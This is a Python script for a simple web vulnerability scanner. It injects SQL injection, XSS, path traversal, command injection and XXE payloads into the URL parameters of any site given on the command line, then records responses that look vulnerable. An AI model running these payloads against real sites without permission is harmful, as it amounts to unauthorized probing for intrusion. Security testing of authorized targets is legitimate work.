#!/usr/bin/env python3
"""
Payload Tester Module
"""

import requests
import urllib.parse

class PayloadTester:
    def __init__(self, url):
        self.url = url
        self.results = []
        
        # Payload database
        self.payloads = {
            'sql_injection': [
                "'",
                "\"",
                "' OR '1'='1",
                "' OR '1'='1'--",
                "admin'--",
                "1' ORDER BY 1--",
                "1' UNION SELECT NULL--",
                "' AND 1=1--",
                "' AND 1=2--"
            ],
            'xss': [
                "<script>alert(1)</script>",
                "<img src=x onerror=alert(1)>",
                "\"><script>alert(1)</script>",
                "<svg onload=alert(1)>",
                "<body onload=alert(1)>"
            ],
            'path_traversal': [
                "../../../etc/passwd",
                "..\\..\\..\\windows\\win.ini",
                "/etc/passwd",
                "C:\\windows\\win.ini"
            ],
            'command_injection': [
                "; ls",
                "| ls",
                "`ls`",
                "$(ls)"
            ],
            'xxe': [
                "<!DOCTYPE test [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>",
                "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]>"
            ]
        }
    
    def test(self):
        """Test all payloads"""
        print(f"🎯 Testing payloads on: {self.url}")
        
        # Extract parameters from URL
        parsed_url = urllib.parse.urlparse(self.url)
        query_params = urllib.parse.parse_qs(parsed_url.query)
        
        if not query_params:
            print(f"  ❌ No parameters found in URL")
            return self.results
        
        print(f"  Found {len(query_params)} parameter(s)")
        
        # Test each parameter with each payload type
        for param_name in query_params.keys():
            print(f"\n  Testing parameter: {param_name}")
            
            for payload_type, payload_list in self.payloads.items():
                for payload in payload_list[:3]:  # Test first 3 payloads of each type
                    result = self.test_payload(param_name, payload, payload_type)
                    if result:
                        self.results.append(result)
        
        self.print_results()
        return self.results
    
    def test_payload(self, param_name, payload, payload_type):
        """Test single payload"""
        parsed_url = urllib.parse.urlparse(self.url)
        query_params = urllib.parse.parse_qs(parsed_url.query)
        
        # Replace parameter value with payload
        query_params[param_name] = [payload]
        
        # Reconstruct URL
        new_query = urllib.parse.urlencode(query_params, doseq=True)
        target_url = urllib.parse.urlunparse((
            parsed_url.scheme,
            parsed_url.netloc,
            parsed_url.path,
            parsed_url.params,
            new_query,
            parsed_url.fragment
        ))
        
        try:
            response = requests.get(
                target_url,
                timeout=10,
                verify=False,
                headers={
                    'User-Agent': 'Mozilla/5.0 (Payload Tester)'
                }
            )
            
            # Analyze response
            analysis = self.analyze_response(response, payload_type, payload)
            
            if analysis['vulnerable']:
                print(f"    ⚠️  {payload_type.upper()}: {payload[:20]}...")
                return {
                    'parameter': param_name,
                    'payload_type': payload_type,
                    'payload': payload,
                    'url': target_url,
                    'status_code': response.status_code,
                    'evidence': analysis['evidence']
                }
            
        except Exception as e:
            pass
        
        return None
    
    def analyze_response(self, response, payload_type, payload):
        """Analyze response for signs of vulnerability"""
        analysis = {
            'vulnerable': False,
            'evidence': ''
        }
        
        content = response.text.lower()
        payload_lower = payload.lower()
        
        # Check based on payload type
        if payload_type == 'sql_injection':
            sql_errors = [
                'sql syntax',
                'mysql error',
                'warning: mysql',
                'unclosed quotation',
                'you have an error in your sql syntax'
            ]
            
            for error in sql_errors:
                if error in content:
                    analysis['vulnerable'] = True
                    analysis['evidence'] = f"SQL error found: {error}"
                    break
        
        elif payload_type == 'xss':
            # Check if payload appears in response
            if payload_lower in content:
                analysis['vulnerable'] = True
                analysis['evidence'] = "Payload reflected in response"
        
        elif payload_type == 'path_traversal':
            # Check for file contents in response
            file_indicators = [
                'root:x:',
                'bin/bash',
                'for 16-bit app support',
                '[fonts]',
                '[extensions]'
            ]
            
            for indicator in file_indicators:
                if indicator in content:
                    analysis['vulnerable'] = True
                    analysis['evidence'] = f"File content found: {indicator}"
                    break
        
        return analysis
    
    def print_results(self):
        """Print test results"""
        print(f"\n📊 PAYLOAD TEST RESULTS:")
        print(f"  URL: {self.url}")
        print(f"  Payloads tested: {sum(len(p) for p in self.payloads.values())}")
        print(f"  Vulnerabilities found: {len(self.results)}")
        
        if self.results:
            print(f"\n  🎯 VULNERABILITIES FOUND:")
            
            # Group by parameter
            param_results = {}
            for result in self.results:
                param = result['parameter']
                if param not in param_results:
                    param_results[param] = []
                param_results[param].append(result)
            
            for param, vulns in param_results.items():
                print(f"\n    Parameter: {param}")
                for vuln in vulns:
                    print(f"      • {vuln['payload_type'].upper()}: {vuln['payload'][:30]}...")
                    print(f"        Evidence: {vuln['evidence']}")
        else:
            print(f"\n  ✅ No vulnerabilities found!")

if __name__ == "__main__":
    import sys
    if len(sys.argv) != 2:
        print("Usage: python3 payload_tester.py <url_with_parameters>")
        print("Example: python3 payload_tester.py https://example.com/search?q=test")
        sys.exit(1)
    
    tester = PayloadTester(sys.argv[1])
    results = tester.test()
    
    # Save results
    import os
    from urllib.parse import urlparse
    
    scan_dir = os.path.expanduser("~/scan_results")
    os.makedirs(scan_dir, exist_ok=True)
    
    parsed = urlparse(sys.argv[1])
    domain = parsed.netloc or parsed.path
    if not domain:
        domain = "unknown"
    
    filename = f"{scan_dir}/payloads_{domain}.txt"
    
    with open(filename, 'w') as f:
        f.write(f"Payload Test Results\n")
        f.write("="*50 + "\n")
        f.write(f"Target URL: {sys.argv[1]}\n")
        f.write(f"Vulnerabilities Found: {len(results)}\n\n")
        
        if results:
            f.write("VULNERABILITIES:\n")
            
            # Group by parameter
            param_results = {}
            for result in results:
                param = result['parameter']
                if param not in param_results:
                    param_results[param] = []
                param_results[param].append(result)
            
            for param, vulns in param_results.items():
                f.write(f"\nParameter: {param}\n")
                f.write("-" * 40 + "\n")
                
                for vuln in vulns:
                    f.write(f"\nType: {vuln['payload_type'].upper()}\n")
                    f.write(f"Payload: {vuln['payload']}\n")
                    f.write(f"URL: {vuln['url']}\n")
                    f.write(f"Status Code: {vuln['status_code']}\n")
                    f.write(f"Evidence: {vuln['evidence']}\n")
        else:
            f.write("\n✅ No vulnerabilities found!\n")
    
    print(f"\n📁 Results saved to: {filename}")